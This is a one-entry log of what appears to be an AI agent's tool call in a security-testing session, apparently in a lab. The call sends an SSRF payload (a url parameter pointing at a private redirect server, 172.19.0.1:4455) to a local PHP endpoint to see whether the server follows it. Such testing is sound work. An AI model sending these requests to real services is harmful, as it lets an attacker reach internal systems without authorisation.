# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察 ThreadingHTTPServer 后 SSRF 是否成功触达重定向链；失败即证伪收口","directly_call_identifier":"ssrf_redirect_threaded_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://172.19.0.1:4455/","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"content":"ThreadingHTTPServer 已重启并本机确认 302，执行最终一次 SSRF 重定向链测试后收口","id":"verify_redirect_server_up","op":"doing"}]}
```

